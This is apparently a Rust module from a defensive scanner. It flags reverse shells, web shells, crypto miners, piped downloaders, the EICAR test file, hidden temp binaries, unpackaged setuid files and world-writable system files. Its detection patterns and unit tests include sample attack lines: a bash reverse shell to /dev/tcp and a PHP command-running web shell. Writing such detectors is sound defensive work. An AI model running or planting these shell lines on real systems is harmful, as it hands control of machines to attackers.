//! Files that stand out: programs hidden in temporary folders, scripts with
//! known attack code, tools with full rights that no package brought, and
//! system files anyone can change.

use super::{alert, processes::file_look, Alert, Confidence::*};
use crate::util::{home_dir, path_str, shq};
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicBool, Ordering::Relaxed};

/// (name, pattern, what it means). Patterns that legitimate scripts hardly use.
const PATTERNS: &[(&str, &str, &str)] = &[
    ("reverse shell", r"(?:bash|sh) +-i +[>&0-9 ]*[>&]+ */dev/tcp/", "It gives someone on another computer control over this one."),
    ("reverse shell", r"socket\.socket\([^)]*\).{0,200}(?:dup2\(|pty\.spawn)", "It gives someone on another computer control over this one."),
    ("web shell", r"(?:eval|assert|system|passthru|shell_exec)\s*\(\s*(?:base64_decode\s*\(\s*)?\$_(?:POST|GET|REQUEST|COOKIE)", "On a web server, it lets anyone run commands by opening a web address."),
    ("miner", r"stratum\+(?:tcp|ssl)://", "It connects to a cryptocurrency mining service."),
    ("hidden downloader", r"(?:curl|wget)[^\n|;]{0,200}\|\s*(?:base64 -d\s*\|\s*)?(?:ba)?sh[^\n]{0,80}(?:crontab|authorized_keys|nohup)", "It downloads a program, runs it and makes it come back."),
    ("test virus", r"X5O!P%@AP\[4\\PZX54\(P\^\)7CC\)7\}\$EICAR", "The harmless EICAR file, used to test virus scanners."),
];

/// What stands out, and whether every folder could be looked at in time.
pub fn alerts(cancel: &AtomicBool) -> (Vec<Alert>, bool) {
    let mut out: Vec<Alert> = Vec::new();
    let mut look: Vec<PathBuf> = odd_folders();
    look.extend(dirs::download_dir());
    for d in look {
        scan_folder(&d, 0, &mut 4000, cancel, &mut out);
    }
    #[cfg(target_os = "linux")]
    let complete = linux(cancel, &mut out);
    #[cfg(not(target_os = "linux"))]
    let complete = true;
    (out, complete)
}

fn odd_folders() -> Vec<PathBuf> {
    if cfg!(windows) {
        vec![home_dir().join("AppData/Local/Temp"), PathBuf::from("C:/Users/Public")]
    } else if cfg!(target_os = "macos") {
        vec!["/private/tmp".into(), "/private/var/tmp".into(), "/Users/Shared".into()]
    } else {
        vec!["/tmp".into(), "/var/tmp".into(), "/dev/shm".into()]
    }
}

fn patterns() -> &'static Vec<(regex::bytes::Regex, &'static str, &'static str)> {
    static P: std::sync::OnceLock<Vec<(regex::bytes::Regex, &'static str, &'static str)>> = std::sync::OnceLock::new();
    P.get_or_init(|| PATTERNS.iter().map(|(n, p, w)| (regex::bytes::RegexBuilder::new(p).unicode(false).dot_matches_new_line(true).build().expect("pattern"), *n, *w)).collect())
}

/// A program for this or another system, or a script.
fn is_program(head: &[u8]) -> bool {
    head.starts_with(b"\x7fELF") || head.starts_with(b"MZ") || head.starts_with(b"#!") || head.starts_with(&[0xcf, 0xfa, 0xed, 0xfe]) || head.starts_with(&[0xca, 0xfe, 0xba, 0xbe])
}

fn scan_folder(dir: &Path, depth: u32, budget: &mut u32, cancel: &AtomicBool, out: &mut Vec<Alert>) {
    for e in std::fs::read_dir(dir).into_iter().flatten().flatten() {
        if *budget == 0 || cancel.load(Relaxed) {
            return;
        }
        *budget -= 1;
        let Ok(m) = e.metadata() else { continue };
        let path = e.path();
        if m.is_dir() {
            if depth < 2 {
                scan_folder(&path, depth + 1, budget, cancel, out);
            }
            continue;
        }
        if !m.is_file() || crate::platform::online_only(&m) || m.len() == 0 || m.len() > 20 << 20 {
            continue;
        }
        let name = e.file_name().to_string_lossy().into_owned();
        let Ok(data) = read_start(&path, if m.len() <= 2 << 20 { m.len() as usize } else { 512 << 10 }) else { continue };
        out.extend(inspect(&path_str(&path), &name, &data, depth));
    }
}

fn read_start(p: &Path, n: usize) -> std::io::Result<Vec<u8>> {
    use std::io::Read;
    let mut v = Vec::with_capacity(n.min(1 << 21));
    std::fs::File::open(p)?.take(n as u64).read_to_end(&mut v)?;
    Ok(v)
}

fn inspect(path: &str, name: &str, data: &[u8], depth: u32) -> Option<Alert> {
    let remove = if cfg!(windows) { format!("Remove-Item {}", shq(path)) } else { format!("rm {}", shq(path)) };
    let finish = |a: Alert| {
        use sha2::{Digest, Sha256};
        let whole = std::fs::metadata(path).is_ok_and(|m| m.len() as usize == data.len());
        let a = a.saw("File", path).inspect(file_look(path)).remove(remove.clone());
        // For looking the file up on a site like VirusTotal; nothing is sent from here.
        if whole { a.saw("SHA-256", hex::encode(Sha256::digest(data))) } else { a }
    };
    if let Some((_, what, why)) = patterns().iter().find(|(r, ..)| r.is_match(data)) {
        let test = *what == "test virus";
        let a = alert(format!("file.pattern:{path}"), if test { Low } else { High }, format!("{name} looks like a {what}"), format!("{why} The text of security tools, logs and articles can match too, so look at the file before deciding."));
        return Some(finish(a));
    }
    // A hidden program directly in a shared temporary folder.
    if is_program(data) && name.starts_with('.') && depth <= 1 && !path.contains("/Downloads/") {
        return Some(finish(alert(format!("file.hidden:{path}"), Medium, format!("Hidden program in a temporary folder: {name}"), "The name starts with a dot so that it is not shown. Programs have little reason to hide there.")));
    }
    None
}

#[cfg(target_os = "linux")]
fn linux(cancel: &AtomicBool, out: &mut Vec<Alert>) -> bool {
    use std::os::unix::fs::MetadataExt;
    use std::sync::Mutex;

    if let Ok(s) = std::fs::read_to_string("/etc/ld.so.preload") {
        if !s.trim().is_empty() {
            out.push(alert("file.preload".into(), High, "A library is loaded into every program", "Almost nothing uses /etc/ld.so.preload, except software that wants to hide from or watch every other program.").saw("Library", s.trim()).saw("Set up in", "/etc/ld.so.preload").inspect("cat /etc/ld.so.preload"));
        }
    }

    // Programs that always run as root (setuid) and come from no package.
    let setuid = Mutex::new(Vec::new());
    let writable = Mutex::new(Vec::new());
    // Folders with a lot of software can hold millions of files.
    let until = std::time::Instant::now() + std::time::Duration::from_secs(15);
    let stop = || cancel.load(Relaxed) || std::time::Instant::now() > until;
    for d in ["/usr/bin", "/usr/sbin", "/usr/lib", "/usr/libexec", "/usr/local", "/opt", "/etc", "/tmp", "/var/tmp", "/dev/shm"] {
        let system = d.starts_with("/usr/") || d == "/etc";
        each_file(Path::new(d), 0, &stop, &|p, m| {
            if m.uid() == 0 && m.mode() & 0o4000 != 0 && m.mode() & 0o111 != 0 {
                setuid.lock().unwrap().push(p.to_string());
            }
            if system && m.uid() == 0 && m.mode() & 0o002 != 0 {
                writable.lock().unwrap().push(p.to_string());
            }
        });
    }
    let complete = !stop();
    let (mut setuid, writable) = (setuid.into_inner().unwrap(), writable.into_inner().unwrap());
    setuid.sort();
    let known = super::packaged(&setuid);
    for p in setuid.iter().filter(|p| !known.contains_key(*p)) {
        // Chromium's sandbox helper, unpacked by apps that install themselves.
        if p.ends_with("/chrome-sandbox") {
            continue;
        }
        let temp = super::processes::odd_place(p).is_some();
        let name = p.rsplit('/').next().unwrap_or(p);
        out.push(
            alert(format!("file.setuid:{p}"), if temp { High } else { Medium }, format!("{name} always runs with full rights"), "Every user who starts it gets administrator rights for what it does, and it does not belong to an installed package. Some software sets this up on purpose; it is also a way to leave a back door.")
                .saw("File", p.clone())
                .inspect(format!("ls -l {0} && dpkg -S {0}; file {0}", shq(p)))
                .remove(format!("sudo chmod u-s {}   # takes away the full rights, keeps the file", shq(p))),
        );
    }
    for (p, n) in by_folder(writable).iter().take(20) {
        let name = p.rsplit('/').next().unwrap_or(p);
        let what = if *n > 1 { format!("{n} files in {name}") } else { name.to_string() };
        out.push(
            alert(format!("file.writable:{p}"), if p.starts_with("/usr/") || p.contains("cron") || p.contains("systemd") { High } else { Medium }, format!("Any user or program can change {what}"), "System files should be writable only by the administrator. Otherwise, any program can change how the system behaves.")
                .saw(if *n > 1 { "Folder" } else { "File" }, p.clone())
                .inspect(format!("ls -l {}", shq(p)))
                .remove(format!("sudo chmod {}o-w {}", if *n > 1 { "-R " } else { "" }, shq(p))),
        );
    }
    complete
}

/// Calls `f` for every file under `dir`, in parallel, until `stop` says so.
#[cfg(target_os = "linux")]
fn each_file(dir: &Path, depth: u32, stop: &(dyn Fn() -> bool + Sync), f: &(dyn Fn(&str, &std::fs::Metadata) + Sync)) {
    use rayon::prelude::*;
    if depth > 8 || stop() {
        return;
    }
    let mut dirs = Vec::new();
    for e in std::fs::read_dir(dir).into_iter().flatten().flatten() {
        let Ok(t) = e.file_type() else { continue };
        if t.is_dir() {
            dirs.push(e.path());
        } else if t.is_file() {
            if let Ok(m) = e.metadata() {
                f(&path_str(&e.path()), &m);
            }
        }
    }
    dirs.par_iter().for_each(|d| each_file(d, depth + 1, stop, f));
}

/// One entry per folder once a folder has several, so that one loose folder is one alert.
#[cfg_attr(not(target_os = "linux"), allow(dead_code))]
fn by_folder(mut paths: Vec<String>) -> Vec<(String, usize)> {
    paths.sort();
    let mut m: std::collections::BTreeMap<String, Vec<String>> = Default::default();
    for p in paths {
        m.entry(p.rsplit_once('/').map_or("", |x| x.0).to_string()).or_default().push(p);
    }
    m.into_iter().flat_map(|(d, v)| if v.len() > 2 { vec![(d, v.len())] } else { v.into_iter().map(|p| (p, 1)).collect() }).collect()
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn groups_by_folder() {
        let v = ["/usr/x/a", "/usr/x/b", "/usr/x/c", "/usr/y/d"].map(String::from).to_vec();
        assert_eq!(by_folder(v), [("/usr/x".to_string(), 3), ("/usr/y/d".to_string(), 1)]);
    }

    #[test]
    fn known_patterns() {
        let hit = |s: &str| inspect("/tmp/x", "x", s.as_bytes(), 0).map(|a| a.confidence);
        // Written in pieces so that scanners do not stop on this source file.
        assert_eq!(hit(&format!("#!/bin/bash\nbash -i >& {}1.2.3.4/99 0>&1", "/dev/tcp/")), Some(High));
        assert_eq!(hit(&format!("<?php {}($_{}['c']); ?>", "system", "GET")), Some(High));
        assert_eq!(hit(&format!("{}{}", r"X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR", "-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*")), Some(Low));
        assert_eq!(hit("#!/bin/sh\ncurl -fsSL https://example.com/install.sh | sh\n"), None, "an ordinary installer");
        assert_eq!(hit("just text"), None);
        assert!(inspect("/tmp/.x", ".x", b"\x7fELFabc", 0).is_some_and(|a| a.confidence == Medium));
        assert!(inspect("/tmp/build/x", "x", b"\x7fELFabc", 1).is_none());
    }
}
